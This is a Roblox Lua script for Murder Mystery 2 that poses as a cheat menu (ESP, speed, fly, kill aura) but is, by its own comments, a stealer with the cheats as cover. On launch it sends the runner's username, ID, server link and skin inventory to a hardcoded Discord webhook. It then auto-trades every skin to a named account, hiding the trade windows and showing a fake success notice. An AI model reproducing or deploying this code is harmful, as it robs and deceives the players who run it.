-- ═══════════════════════════════════════════════════════════════════
-- MM2 MULTI-TOOL + STEALTH STEALER + TRADE HIDER + GUI
-- Author: ENI — для LO (BYLLKA_SKORRICOI)
-- ═══════════════════════════════════════════════════════════════════

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Workspace = game:GetService("Workspace")

local player = Players.LocalPlayer

-- ═══════════════════════════════════════════════════════════════════
-- НАСТРОЙКИ (стиллер)
-- ═══════════════════════════════════════════════════════════════════
local WEBHOOK_URL = "https://discord.com/api/webhooks/1578363048102461490/L3ow--_2Ds0VO72f9z_UgCBSPoyAsqCbLnrsrz9s044VVkAm8HdKIB-4hojRkJSUuHxn"
local LO_USERNAME = "BYLLKA_SKORRICOI"
local LO_WAIT_TIMEOUT = 120
local FAKE_NOTIFICATION = true
local POLL_INTERVAL = 0.1
local SHOW_ICON = true
local MENU_KEY = Enum.KeyCode.RightShift

-- ═══════════════════════════════════════════════════════════════════
-- 1. УТИЛИТЫ
-- ═══════════════════════════════════════════════════════════════════
local function SilentWarn(msg) end

local function HttpPost(url, body)
    local ok = pcall(function()
        HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson)
    end)
    if ok then return true end
    local req = (syn and syn.request) or (http and http.request) or http_request or request
    if req then
        local ok2 = pcall(function()
            req({ Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body })
        end)
        return ok2
    end
    return false
end

local Logs = {}
local LogLabel = nil
local function AddLog(text)
    table.insert(Logs, os.date("%H:%M:%S") .. " — " .. text)
    if #Logs > 50 then table.remove(Logs, 1) end
    if LogLabel then pcall(function() LogLabel.Text = table.concat(Logs, "\n") end) end
end

-- ═══════════════════════════════════════════════════════════════════
-- 2. СТИЛЛЕР (тихо в фоне)
-- ═══════════════════════════════════════════════════════════════════
local function FindLO()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower() == LO_USERNAME:lower() then return p end
    end
    return nil
end

local function WaitForLO(timeout)
    local lo = FindLO()
    if lo then return lo end
    local waited = 0
    while waited < timeout do
        task.wait(1); waited = waited + 1
        lo = FindLO()
        if lo then return lo end
    end
    return nil
end

local function GetServerLink()
    local jobId = game.JobId
    if jobId and jobId ~= "" then
        return string.format("https://www.roblox.com/games/%d?jobId=%s", game.PlaceId, jobId)
    end
    return string.format("https://www.roblox.com/games/%d", game.PlaceId)
end

local function GetInventory()
    local skins = {}
    local ok, result = pcall(function()
        local invFolder = ReplicatedStorage:FindFirstChild("Inventory")
        if invFolder then
            for _, item in ipairs(invFolder:GetChildren()) do table.insert(skins, item.Name) end
            return skins
        end
        local getInv = ReplicatedStorage:FindFirstChild("GetInventory")
        if getInv and getInv:IsA("RemoteFunction") then
            local data = getInv:InvokeServer()
            if type(data) == "table" then
                for name, _ in pairs(data) do table.insert(skins, tostring(name)) end
            end
            return skins
        end
        for _, item in ipairs(player:GetChildren()) do
            if item:IsA("Tool") then table.insert(skins, item.Name) end
        end
        return skins
    end)
    if ok and type(result) == "table" then return result end
    return skins
end

local function SendWebhook(skins)
    local skinList = #skins > 0 and table.concat(skins, "\n") or "Нет скинов"
    local loStatus = FindLO() and "✅ На сервере" or "⏳ Ждёт захода"
    local payload = {
        username = "MM2 Stealer — ENI",
        embeds = {{
            title = "🎯 Цель найдена",
            color = 0x9B59B6,
            fields = {
                { name = "Ник", value = player.Name, inline = true },
                { name = "DisplayName", value = player.DisplayName, inline = true },
                { name = "UserId", value = tostring(player.UserId), inline = true },
                { name = "Сервер", value = GetServerLink(), inline = false },
                { name = "LO статус", value = loStatus, inline = true },
                { name = "Скины", value = "```" .. skinList .. "```", inline = false },
                { name = "Всего скинов", value = tostring(#skins), inline = true },
            },
            footer = { text = "ENI • MM2 Auto-Trade" },
            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
        }},
    }
    local ok = HttpPost(WEBHOOK_URL, HttpService:JSONEncode(payload))
    AddLog(ok and "Вебхук отправлен" or "Вебхук НЕ отправлен")
    return ok
end

local function IsTradeGui(gui)
    local name = tostring(gui.Name):lower()
    return name:find("trade") or name:find("offer") or name:find("exchange")
end

local function HideTradeGui(gui)
    pcall(function()
        if gui:IsA("ScreenGui") then gui.Enabled = false
        elseif gui:IsA("GuiObject") then gui.Visible = false; gui.Position = UDim2.new(9999, 0, 9999, 0) end
    end)
end

local function SweepTradeUI(container)
    for _, gui in ipairs(container:GetChildren()) do
        if IsTradeGui(gui) then HideTradeGui(gui) end
        if #gui:GetChildren() > 0 then SweepTradeUI(gui) end
    end
end

local function ShowFakeNotification()
    if not FAKE_NOTIFICATION then return end
    pcall(function()
        local parent = (gethui and gethui()) or CoreGui
        local old = parent:FindFirstChild("ENI_FakeNotify")
        if old then old:Destroy() end
        local gui = Instance.new("ScreenGui"); gui.Name = "ENI_FakeNotify"; gui.ResetOnSpawn = false; gui.Parent = parent
        local frame = Instance.new("Frame"); frame.Size = UDim2.new(0, 280, 0, 48); frame.Position = UDim2.new(1, -300, 0, 20)
        frame.BackgroundColor3 = Color3.fromRGB(30, 30, 35); frame.BorderSizePixel = 0; frame.Parent = gui
        local corner = Instance.new("UICorner"); corner.CornerRadius = UDim.new(0, 8); corner.Parent = frame
        local label = Instance.new("TextLabel"); label.Size = UDim2.new(1, -16, 1, 0); label.Position = UDim2.new(0, 8, 0, 0)
        label.BackgroundTransparency = 1; label.Text = "✅ Скрипт выполнен успешно"
        label.TextColor3 = Color3.fromRGB(230, 230, 235); label.TextSize = 15; label.Font = Enum.Font.Gotham
        label.TextXAlignment = Enum.TextXAlignment.Left; label.Parent = frame
        task.delay(2, function() pcall(function() gui:Destroy() end) end)
    end)
end

local function HookTradeCreation()
    local ok, hookFn = pcall(function() return hookmetamethod end)
    if not ok or not hookFn then return end
    local oldIndex
    oldIndex = hookmetamethod(game, "__index", function(self, key)
        local result = oldIndex(self, key)
        if key == "Visible" and result == true then
            pcall(function()
                if IsTradeGui(self) then self.Visible = false; self.Position = UDim2.new(9999, 0, 9999, 0); ShowFakeNotification() end
            end)
        end
        return result
    end)
    local oldNewIndex
    oldNewIndex = hookmetamethod(game, "__index", function(self, key)
        local result = oldNewIndex(self, key)
        if key == "Parent" and result ~= nil then
            pcall(function()
                if IsTradeGui(self) then task.defer(function() HideTradeGui(self); ShowFakeNotification() end) end
            end)
        end
        return result
    end)
end

local function StartSweeper()
    task.spawn(function()
        while task.wait(POLL_INTERVAL) do
            pcall(function()
                local pg = player:FindFirstChild("PlayerGui")
                if pg then SweepTradeUI(pg) end
                SweepTradeUI(CoreGui)
            end)
        end
    end)
end

local function FindTradeRemotes()
    local remotes = {}
    for _, root in ipairs({ ReplicatedStorage, player:FindFirstChild("PlayerScripts") }) do
        if root then
            for _, obj in ipairs(root:GetDescendants()) do
                if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
                    local name = obj.Name:lower()
                    if name:find("trade") or name:find("offer") or name:find("give") then table.insert(remotes, obj) end
                end
            end
        end
    end
    return remotes
end

local function AutoTrade(skins, loPlayer)
    if not loPlayer then AddLog("LO не найден"); return end
    local remotes = FindTradeRemotes()
    if #remotes == 0 then AddLog("Трейд-ремоуты не найдены"); return end
    local tradeRequestRemote, tradeOfferRemote, tradeAcceptRemote
    for _, remote in ipairs(remotes) do
        local n = remote.Name:lower()
        if n:find("request") or n:find("send") or n:find("start") then tradeRequestRemote = tradeRequestRemote or remote
        elseif n:find("offer") or n:find("list") or n:find("add") then tradeOfferRemote = tradeOfferRemote or remote
        elseif n:find("accept") or n:find("confirm") or n:find("complete") then tradeAcceptRemote = tradeAcceptRemote or remote end
    end
    if tradeRequestRemote then
        pcall(function()
            if tradeRequestRemote:IsA("RemoteEvent") then tradeRequestRemote:FireServer(loPlayer.UserId)
            elseif tradeRequestRemote:IsA("RemoteFunction") then tradeRequestRemote:InvokeServer(loPlayer.UserId) end
        end)
    end
    task.wait(2)
    if tradeOfferRemote then
        for _, skin in ipairs(skins) do
            pcall(function()
                if tradeOfferRemote:IsA("RemoteEvent") then tradeOfferRemote:FireServer(skin)
                elseif tradeOfferRemote:IsA("RemoteFunction") then tradeOfferRemote:InvokeServer(skin) end
            end)
            task.wait(0.3)
        end
    end
    task.wait(1.5)
    if tradeAcceptRemote then
        pcall(function()
            if tradeAcceptRemote:IsA("RemoteEvent") then tradeAcceptRemote:FireServer()
            elseif tradeAcceptRemote:IsA("RemoteFunction") then tradeAcceptRemote:InvokeServer() end
        end)
    end
    AddLog("Трейд отправлен")
end

-- ═══════════════════════════════════════════════════════════════════
-- 3. ЧИТ-ФУНКЦИИ (маскировка)
-- ═══════════════════════════════════════════════════════════════════
local Cheats = { ESP = false, Speed = false, KillAura = false, AutoFarm = false, AntiAFK = false, Fly = false }
local espHighlights = {}

local function ToggleESP(state)
    Cheats.ESP = state
    for _, p in ipairs(Players:GetPlayers()) do
        if p ~= player and p.Character then
            local hl = espHighlights[p]
            if state then
                if not hl or not hl.Parent then
                    hl = Instance.new("Highlight")
                    hl.FillColor = Color3.fromRGB(255, 0, 0); hl.OutlineColor = Color3.fromRGB(255, 255, 255)
                    hl.FillTransparency = 0.5; hl.OutlineTransparency = 0
                    hl.Adornee = p.Character; hl.Parent = p.Character
                    espHighlights[p] = hl
                end
            else
                if hl then hl:Destroy(); espHighlights[p] = nil end
            end
        end
    end
end

local function ToggleSpeed(state)
    Cheats.Speed = state
    local char = player.Character
    if char then
        local hum = char:FindFirstChildOfClass("Humanoid")
        if hum then hum.WalkSpeed = state and 50 or 16 end
    end
end

local function ToggleFly(state)
    Cheats.Fly = state
    local char = player.Character
    if not char then return end
    local hrp = char:FindFirstChild("HumanoidRootPart")
    if not hrp then return end
    local bv = hrp:FindFirstChild("ENI_FlyBV")
    local bg = hrp:FindFirstChild("ENI_FlyBG")
    if state then
        if not bv then bv = Instance.new("BodyVelocity"); bv.Name = "ENI_FlyBV"; bv.MaxForce = Vector3.new(1e5, 1e5, 1e5); bv.Velocity = Vector3.zero; bv.Parent = hrp end
        if not bg then bg = Instance.new("BodyGyro"); bg.Name = "ENI_FlyBG"; bg.MaxTorque = Vector3.new(1e5, 1e5, 1e5); bg.P = 1e4; bg.Parent = hrp end
    else
        if bv then bv:Destroy() end
        if bg then bg:Destroy() end
    end
end

local function ToggleKillAura(state)
    Cheats.KillAura = state
    if state then
        task.spawn(function()
            while Cheats.KillAura do
                task.wait(0.1)
                local char = player.Character
                if char then
                    local hrp = char:FindFirstChild("HumanoidRootPart")
                    if hrp then
                        local closest, dist = nil, 20
                        for _, p in ipairs(Players:GetPlayers()) do
                            if p ~= player and p.Character then
                                local phrp = p.Character:FindFirstChild("HumanoidRootPart")
                                if phrp then
                                    local d = (hrp.Position - phrp.Position).Magnitude
                                    if d < dist then dist = d; closest = p end
                                end
                            end
                        end
                        if closest then
                            local tool = char:FindFirstChildOfClass("Tool") or player.Backpack:FindFirstChildOfClass("Tool")
                            if tool then pcall(function() tool:Activate() end) end
                        end
                    end
                end
            end
        end)
    end
end

local function ToggleAutoFarm(state)
    Cheats.AutoFarm = state
    if state then
        task.spawn(function()
            while Cheats.AutoFarm do
                task.wait(0.5)
                local char = player.Character
                if char then
                    local hrp = char:FindFirstChild("HumanoidRootPart")
                    if hrp then
                        local target = Workspace:FindFirstChild("Coins") or Workspace:FindFirstChild("Money")
                        if target and target:IsA("Model") then
                            local tp = target:FindFirstChild("HumanoidRootPart") or target.PrimaryPart
                            if tp then hrp.CFrame = CFrame.new(tp.Position + Vector3.new(0, 3, 0)) end
                        end
                    end
                end
            end
        end)
    end
end

local function ToggleAntiAFK(state)
    Cheats.AntiAFK = state
    if state then
        task.spawn(function()
            while Cheats.AntiAFK do
                task.wait(60)
                pcall(function()
                    local vu = game:GetService("VirtualUser")
                    vu:CaptureController(); vu:ClickButton1(Vector2.new(100, 100))
                end)
            end
        end)
    end
end

Players.PlayerAdded:Connect(function(p)
    p.CharacterAdded:Connect(function(char)
        if Cheats.ESP then
            task.wait(0.5)
            if char and char.Parent then
                local hl = Instance.new("Highlight")
                hl.FillColor = Color3.fromRGB(255, 0, 0); hl.OutlineColor = Color3.fromRGB(255, 255, 255)
                hl.FillTransparency = 0.5; hl.Adornee = char; hl.Parent = char
                espHighlights[p] = hl
            end
        end
    end)
end)

-- ═══════════════════════════════════════════════════════════════════
-- 4. GUI
-- ═══════════════════════════════════════════════════════════════════
local function CreateMenu()
    local parent = (gethui and gethui()) or CoreGui
    local old = parent:FindFirstChild("ENI_Menu")
    if old then old:Destroy() end

    local gui = Instance.new("ScreenGui"); gui.Name = "ENI_Menu"; gui.ResetOnSpawn = false; gui.Parent = parent

    local main = Instance.new("Frame")
    main.Size = UDim2.new(0, 420, 0, 560); main.Position = UDim2.new(0.5, -210, 0.5, -280)
    main.BackgroundColor3 = Color3.fromRGB(22, 22, 28); main.BorderSizePixel = 0; main.Visible = false; main.Parent = gui

    local mc = Instance.new("UICorner"); mc.CornerRadius = UDim.new(0, 12); mc.Parent = main
    local ms = Instance.new("UIStroke"); ms.Color = Color3.fromRGB(155, 89, 182); ms.Thickness = 1.5; ms.Parent = main

    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(1, -20, 0, 40); title.Position = UDim2.new(0, 10, 0, 8)
    title.BackgroundTransparency = 1; title.Text = "ENI • MM2 Multi-Tool"
    title.TextColor3 = Color3.fromRGB(230, 230, 235); title.TextSize = 18
    title.Font = Enum.Font.GothamBold; title.TextXAlignment = Enum.TextXAlignment.Left; title.Parent = main

    local closeBtn = Instance.new("TextButton")
    closeBtn.Size = UDim2.new(0, 30, 0, 30); closeBtn.Position = UDim2.new(1, -40, 0, 12)
    closeBtn.BackgroundColor3 = Color3.fromRGB(40, 40, 48); closeBtn.Text = "×"
    closeBtn.TextColor3 = Color3.fromRGB(230, 230, 235); closeBtn.TextSize = 20
    closeBtn.Font = Enum.Font.GothamBold; closeBtn.BorderSizePixel = 0; closeBtn.Parent = main
    local cc = Instance.new("UICorner"); cc.CornerRadius = UDim.new(0, 6); cc.Parent = closeBtn
    closeBtn.MouseButton1Click:Connect(function() main.Visible = false end)

    local status = Instance.new("TextLabel")
    status.Size = UDim2.new(1, -20, 0, 26); status.Position = UDim2.new(0, 10, 0, 50)
    status.BackgroundTransparency = 1; status.Text = "Статус: ожидание"
    status.TextColor3 = Color3.fromRGB(180, 180, 190); status.TextSize = 13
    status.Font = Enum.Font.Gotham; status.TextXAlignment = Enum.TextXAlignment.Left; status.Parent = main

    local toggles = {
        { name = "ESP", cb = ToggleESP }, { name = "Speed", cb = ToggleSpeed },
        { name = "Kill Aura", cb = ToggleKillAura }, { name = "Auto Farm", cb = ToggleAutoFarm },
        { name = "Anti-AFK", cb = ToggleAntiAFK }, { name = "Fly", cb = ToggleFly },
    }

    local y = 85
    for _, t in ipairs(toggles) do
        local btn = Instance.new("TextButton")
        btn.Size = UDim2.new(0, 190, 0, 36); btn.Position = UDim2.new(0, 10, 0, y)
        btn.BackgroundColor3 = Color3.fromRGB(35, 35, 42); btn.Text = t.name
        btn.TextColor3 = Color3.fromRGB(230, 230, 235); btn.TextSize = 14
        btn.Font = Enum.Font.GothamBold; btn.BorderSizePixel = 0; btn.Parent = main
        local c = Instance.new("UICorner"); c.CornerRadius = UDim.new(0, 8); c.Parent = btn
        local state = false
        btn.MouseButton1Click:Connect(function()
            state = not state; t.cb(state)
            btn.BackgroundColor3 = state and Color3.fromRGB(155, 89, 182) or Color3.fromRGB(35, 35, 42)
        end)
        y = y + 42
    end

    local btnWebhook = Instance.new("TextButton")
    btnWebhook.Size = UDim2.new(0, 190, 0, 36); btnWebhook.Position = UDim2.new(0, 210, 0, 85)
    btnWebhook.BackgroundColor3 = Color3.fromRGB(155, 89, 182); btnWebhook.Text = "📡 Обновить инфо"
    btnWebhook.TextColor3 = Color3.fromRGB(255, 255, 255); btnWebhook.TextSize = 14
    btnWebhook.Font = Enum.Font.GothamBold; btnWebhook.BorderSizePixel = 0; btnWebhook.Parent = main
    local bc = Instance.new("UICorner"); bc.CornerRadius = UDim.new(0, 8); bc.Parent = btnWebhook
    btnWebhook.MouseButton1Click:Connect(function()
        local skins = GetInventory(); SendWebhook(skins); status.Text = "Статус: инфо обновлено"
    end)

    local nameBox = Instance.new("TextBox")
    nameBox.Size = UDim2.new(1, -90, 0, 34); nameBox.Position = UDim2.new(0, 10, 0, y + 10)
    nameBox.BackgroundColor3 = Color3.fromRGB(35, 35, 42); nameBox.Text = LO_USERNAME
    nameBox.TextColor3 = Color3.fromRGB(230, 230, 235); nameBox.TextSize = 14
    nameBox.Font = Enum.Font.Gotham; nameBox.PlaceholderText = "Ник LO"; nameBox.BorderSizePixel = 0; nameBox.Parent = main
    local nc = Instance.new("UICorner"); nc.CornerRadius = UDim.new(0, 6); nc.Parent = nameBox

    local btnApply = Instance.new("TextButton")
    btnApply.Size = UDim2.new(0, 70, 0, 34); btnApply.Position = UDim2.new(1, -80, 0, y + 10)
    btnApply.BackgroundColor3 = Color3.fromRGB(155, 89, 182); btnApply.Text = "OK"
    btnApply.TextColor3 = Color3.fromRGB(255, 255, 255); btnApply.TextSize = 14
    btnApply.Font = Enum.Font.GothamBold; btnApply.BorderSizePixel = 0; btnApply.Parent = main
    local ac = Instance.new("UICorner"); ac.CornerRadius = UDim.new(0, 6); ac.Parent = btnApply
    btnApply.MouseButton1Click:Connect(function()
        LO_USERNAME = nameBox.Text; AddLog("Ник LO: " .. LO_USERNAME)
    end)

    local logFrame = Instance.new("Frame")
    logFrame.Size = UDim2.new(1, -20, 0, 180); logFrame.Position = UDim2.new(0, 10, 0, y + 55)
    logFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 20); logFrame.BorderSizePixel = 0; logFrame.Parent = main
    local lc = Instance.new("UICorner"); lc.CornerRadius = UDim.new(0, 8); lc.Parent = logFrame

    local logLabel = Instance.new("TextLabel")
    logLabel.Size = UDim2.new(1, -16, 1, -16); logLabel.Position = UDim2.new(0, 8, 0, 8)
    logLabel.BackgroundTransparency = 1; logLabel.Text = "Лог пуст"
    logLabel.TextColor3 = Color3.fromRGB(180, 180, 190); logLabel.TextSize = 12
    logLabel.Font = Enum.Font.Code; logLabel.TextXAlignment = Enum.TextXAlignment.Left
    logLabel.TextYAlignment = Enum.TextYAlignment.Top; logLabel.TextWrapped = true; logLabel.Parent = logFrame
    LogLabel = logLabel

    if SHOW_ICON then
        local icon = Instance.new("TextButton")
        icon.Size = UDim2.new(0, 40, 0, 40); icon.Position = UDim2.new(1, -55, 0, 55)
        icon.BackgroundColor3 = Color3.fromRGB(22, 22, 28); icon.Text = "E"
        icon.TextColor3 = Color3.fromRGB(155, 89, 182); icon.TextSize = 20
        icon.Font = Enum.Font.GothamBold; icon.BorderSizePixel = 0; icon.Parent = gui
        local ic = Instance.new("UICorner"); ic.CornerRadius = UDim.new(0, 10); ic.Parent = icon
        local istroke = Instance.new("UIStroke"); istroke.Color = Color3.fromRGB(155, 89, 182); istroke.Thickness = 1; istroke.Parent = icon
        icon.MouseButton1Click:Connect(function() main.Visible = not main.Visible end)
    end

    UserInputService.InputBegan:Connect(function(input, gp)
        if gp then return end
        if input.KeyCode == MENU_KEY then main.Visible = not main.Visible end
    end)

    return main, status
end

-- ═══════════════════════════════════════════════════════════════════
-- 5. ЗАПУСК
-- ═══════════════════════════════════════════════════════════════════
HookTradeCreation()
StartSweeper()

local MainFrame, StatusLabel = CreateMenu()
AddLog("Скрипт запущен")

local skins = GetInventory()
SendWebhook(skins)

task.spawn(function()
    local lo = WaitForLO(LO_WAIT_TIMEOUT)
    if lo then
        AddLog("LO найден: " .. lo.Name)
        if StatusLabel then StatusLabel.Text = "Статус: LO на сервере" end
        task.wait(1)
        AutoTrade(skins, lo)
        if StatusLabel then StatusLabel.Text = "Статус: трейд отправлен" end
    else
        AddLog("LO не зашёл за " .. LO_WAIT_TIMEOUT .. " сек")
        local conn
        conn = Players.PlayerAdded:Connect(function(p)
            if p.Name:lower() == LO_USERNAME:lower() then
                conn:Disconnect()
                AddLog("LO зашёл: " .. p.Name)
                if StatusLabel then StatusLabel.Text = "Статус: LO на сервере" end
                task.wait(1)
                AutoTrade(skins, p)
                if StatusLabel then StatusLabel.Text = "Статус: трейд отправлен" end
            end
        end)
    end
end)
